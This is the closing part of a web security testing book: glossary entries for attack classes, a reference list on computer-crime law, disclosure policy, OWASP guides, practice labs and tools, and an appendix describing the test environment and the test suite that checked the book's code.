| Safe harbor | A program's commitment that good-faith research within its rules is authorized. |
| Same-origin policy | The browser rule that stops scripts reading responses from other origins. |
| SameSite | A cookie attribute limiting when browsers send it on cross-site requests. |
| Scope | The assets and techniques a test or program authorizes. |
| security.txt | A file at `/.well-known/security.txt` naming an organisation's security contact (RFC 9116). |
| Single-packet attack | Withholding the last frame of many HTTP/2 requests and sending those frames in one TCP packet so the requests complete together; used for race conditions. |
| SSRF | Server-side request forgery; making the server send requests to destinations of the attacker's choice. |
| SSTI | Server-side template injection; user input evaluated as template code. |
| Stored XSS | XSS whose payload is saved and served to other users. |
| TOCTOU | Time of check to time of use; the gap a race condition exploits. |
| Triage | A program's process of reproducing and assessing a report. |
| VDP | Vulnerability disclosure program; a sanctioned channel for reports, usually without payment. |
| WSTG | OWASP Web Security Testing Guide. |
| XSS | Cross-site scripting; running attacker JavaScript in another user's browser in the site's origin. |
| XXE | XML external entity injection; abusing XML entity resolution to read files or make requests. |
| Zip slip | Archive entries with `../` paths that extract outside the target folder. |

## Appendix D: References

Links were checked on 2026-12-23. Standards and documentation change; where a newer version exists, prefer it.

### Law, policy and disclosure

- [18 U.S.C. § 1030, Computer Fraud and Abuse Act](https://www.law.cornell.edu/uscode/text/18/1030), Legal Information Institute.
- [Computer Misuse Act 1990](https://www.legislation.gov.uk/ukpga/1990/18/contents), legislation.gov.uk.
- [Directive 2013/40/EU on attacks against information systems](https://eur-lex.europa.eu/eli/dir/2013/40/oj), EUR-Lex.
- [Van Buren v. United States, 593 U.S. 374 (2021)](https://www.supremecourt.gov/opinions/20pdf/19-783_k53l.pdf), Supreme Court of the United States.
- [Department of Justice Announces New Policy for Charging Cases under the Computer Fraud and Abuse Act](https://www.justice.gov/opa/pr/department-justice-announces-new-policy-charging-cases-under-computer-fraud-and-abuse-act), US Department of Justice, 19 May 2022.
- [Binding Operational Directive 20-01: Develop and Publish a Vulnerability Disclosure Policy](https://www.cisa.gov/binding-operational-directive-20-01), CISA, 2 September 2020.
- [RFC 9116: A File Format to Aid in Security Vulnerability Disclosure](https://www.rfc-editor.org/rfc/rfc9116), IETF, April 2022.
- [ISO/IEC 29147:2018 Vulnerability disclosure](https://www.iso.org/standard/72311.html) and [ISO/IEC 30111:2019 Vulnerability handling processes](https://www.iso.org/standard/69725.html), ISO.
- [CERT/CC Vulnerability Disclosure Policy](https://certcc.github.io/certcc_disclosure_policy/), CERT Coordination Center.
- [Project Zero vulnerability disclosure policy](https://projectzero.google/vulnerability-disclosure-policy.html), Google.

### Bug bounty programs and severity

- [Disclose.io and Safe Harbor](https://docs.bugcrowd.com/researchers/disclosure/disclose-io-and-safe-harbor/), Bugcrowd documentation.
- [disclose.io policy terms](https://github.com/disclose/dioterms), disclose.io on GitHub.
- [HackerOne Announces Gold Standard Safe Harbor](https://www.hackerone.com/press-release/hackerone-announces-gold-standard-safe-harbor-improve-protections-good-faith-security), HackerOne, 16 November 2022.
- [Vulnerability Rating Taxonomy](https://bugcrowd.com/vrt), Bugcrowd.
- [CVSS v4.0 Specification Document](https://www.first.org/cvss/v4.0/specification-document), FIRST.

### OWASP standards and guides

- [OWASP Top 10:2025](https://top10.owasp.org/2025/0x00_2025-Introduction/).
- [OWASP API Security Project (API Security Top 10 2023)](https://owasp.org/www-project-api-security/).
- [OWASP Web Security Testing Guide](https://owasp.org/www-project-web-security-testing-guide/).
- [OWASP Application Security Verification Standard](https://github.com/OWASP/ASVS).
- OWASP Cheat Sheet Series: [SQL Injection Prevention](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html), [XML External Entity Prevention](https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html), [Cross Site Scripting Prevention](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html), [Authorization](https://cheatsheetseries.owasp.org/cheatsheets/Authorization_Cheat_Sheet.html), [Authentication](https://cheatsheetseries.owasp.org/cheatsheets/Authentication_Cheat_Sheet.html), [Password Storage](https://cheatsheetseries.owasp.org/cheatsheets/Password_Storage_Cheat_Sheet.html), [Cross-Site Request Forgery Prevention](https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html), [Server Side Request Forgery Prevention](https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html), [File Upload](https://cheatsheetseries.owasp.org/cheatsheets/File_Upload_Cheat_Sheet.html).

### Practice targets

- [OWASP Juice Shop](https://owasp.org/www-project-juice-shop/), its guide [Running OWASP Juice Shop](https://help.owasp-juice.shop/part1/running.html), the [companion guide](https://help.owasp-juice.shop/) and its [XXE chapter](https://help.owasp-juice.shop/part2/xxe.html).
- [DVWA](https://github.com/digininja/DVWA), Robin Wood and contributors.
- [OWASP crAPI](https://owasp.org/www-project-crapi/).
- [PortSwigger Web Security Academy](https://portswigger.net/web-security) and [all labs](https://portswigger.net/web-security/all-labs). Topic pages: [SQL injection](https://portswigger.net/web-security/sql-injection), [XSS](https://portswigger.net/web-security/cross-site-scripting), [access control](https://portswigger.net/web-security/access-control), [authentication](https://portswigger.net/web-security/authentication), [JWT](https://portswigger.net/web-security/jwt), [CSRF](https://portswigger.net/web-security/csrf), [CORS](https://portswigger.net/web-security/cors), [clickjacking](https://portswigger.net/web-security/clickjacking), [SSRF](https://portswigger.net/web-security/ssrf), [path traversal](https://portswigger.net/web-security/file-path-traversal), [file upload](https://portswigger.net/web-security/file-upload), [information disclosure](https://portswigger.net/web-security/information-disclosure), [insecure deserialization](https://portswigger.net/web-security/deserialization), [business logic](https://portswigger.net/web-security/logic-flaws), [race conditions](https://portswigger.net/web-security/race-conditions), [API testing](https://portswigger.net/web-security/api-testing), [GraphQL](https://portswigger.net/web-security/graphql).

### Tools

- [Burp Suite Community Edition](https://portswigger.net/burp/communitydownload), PortSwigger.
- [ZAP](https://www.zaproxy.org/).
- [sqlmap](https://sqlmap.org/).
- [crt.sh Certificate Transparency search](https://crt.sh/).

### Research and technical references

- [SQL injection cheat sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet) and [XSS cheat sheet](https://portswigger.net/web-security/cross-site-scripting/cheat-sheet), PortSwigger.
- James Kettle, [Server-Side Template Injection](https://portswigger.net/research/server-side-template-injection), PortSwigger Research, 2015.
- James Kettle, [The single-packet attack: making remote race-conditions 'local'](https://portswigger.net/research/the-single-packet-attack-making-remote-race-conditions-local), PortSwigger Research, 18 October 2023.
- [Zip Slip Vulnerability](https://security.snyk.io/research/zip-slip-vulnerability), Snyk, 2018.
- [RFC 7519: JSON Web Token](https://www.rfc-editor.org/rfc/rfc7519) and [RFC 8725: JSON Web Token Best Current Practices](https://www.rfc-editor.org/rfc/rfc8725), IETF.
- [NIST SP 800-63B: Authentication and Authenticator Management](https://pages.nist.gov/800-63-4/sp800-63b.html), NIST.
- [SameSite updates](https://www.chromium.org/updates/same-site/), the Chromium Projects.
- MDN Web Docs: [Same-origin policy](https://developer.mozilla.org/en-US/docs/Web/Security/Same-origin_policy), [CORS](https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/CORS), [Content Security Policy](https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/CSP).
- [Use the Instance Metadata Service to access instance metadata](https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/configuring-instance-metadata-service.html), AWS documentation.
- [pickle: Python object serialization](https://docs.python.org/3/library/pickle.html), Python documentation.

### Certifications

- [Burp Suite Certified Practitioner](https://portswigger.net/web-security/certification) and [how the exam works](https://portswigger.net/web-security/certification/how-it-works), PortSwigger.
- [WEB-300: Advanced Web Attacks and Exploitation (OSWE)](https://www.offsec.com/courses/web-300/), OffSec.

## Appendix E: How the code was checked

### Environment

All code ran on 2026-12-23 on Linux (kernel 6.18, glibc 2.39) with Python 3.13.18 and SQLite 3.45.1, in a fresh virtual environment with these packages: Flask 3.1.3, Werkzeug 3.1.9, Jinja2 3.1.6, MarkupSafe 3.0.4, itsdangerous 2.2.0, PyJWT 2.15.1, lxml 6.2.1, defusedxml 0.7.1, requests 2.34.2 and pytest 9.2.0. The `getent` command used by the Chapter 7 lab is part of glibc on Linux; on macOS or Windows, run that lab inside a Linux virtual machine or container.

### What ran

Every Python block in the book that does not start with a `not run` comment is a complete file from the `weblab` project and ran as part of the test suite. Running `python -m pytest -q` in the project folder collected and passed 88 tests:

| Test file | Tests | Chapter |
| --- | --- | --- |
| `test_run_lab.py` | 1 | 3 |
| `test_sqli.py` | 6 | 6 |
| `test_injection.py` | 5 | 7 |
| `test_xss.py` | 4 | 8 |
| `test_access.py` | 4 | 9 |
| `test_auth.py` | 8 | 10 |
| `test_csrf_cors.py` | 5 | 11 |
| `test_ssrf.py` | 12 | 12 |
| `test_files.py` | 4 | 13 |
| `test_integrity.py` | 4 | 14 |
| `test_logic.py` | 2 | 15 |
| `test_api.py` | 2 | 16 |
| `test_answers.py` | 31 | Appendix A |

PyJWT emits an `InsecureKeyLengthWarning` during the Chapter 10 tests because the vulnerable lab and its tests deliberately use short keys. The warning is expected and is discussed in Section 10.6. The race condition test in Chapter 15 relies on timing; it passed in 15 out of 15 repeated runs, helped by the deliberate delay in the vulnerable handler.

### What did not run

- Shell commands that need Burp Suite running as a proxy, or Docker images of Juice Shop and DVWA, are marked `# not run`. The virtual-environment setup commands in Section 3.2 were run, in the form shown, to create the test environment. The Docker commands come from each project's official documentation, cited where they appear.
- JavaScript, HTML and GraphQL examples that need a browser or a third-party API are marked `not run`.
- Short fragments in other languages (Node.js, Java, PHP) in Section 6.7 are marked `not run`; they show the standard parameterized-query API of each platform.
- Blocks in `http`, `sql`, `xml`, `text`, `markdown` and `json` format are illustrations of messages, queries and reports, not programs.

### Practice-target walkthroughs

Descriptions of Juice Shop, DVWA and Web Security Academy exercises are based on each project's own documentation and were not replayed against running instances while this book was written. Training apps change between releases; if a detail differs, the project's current documentation wins.
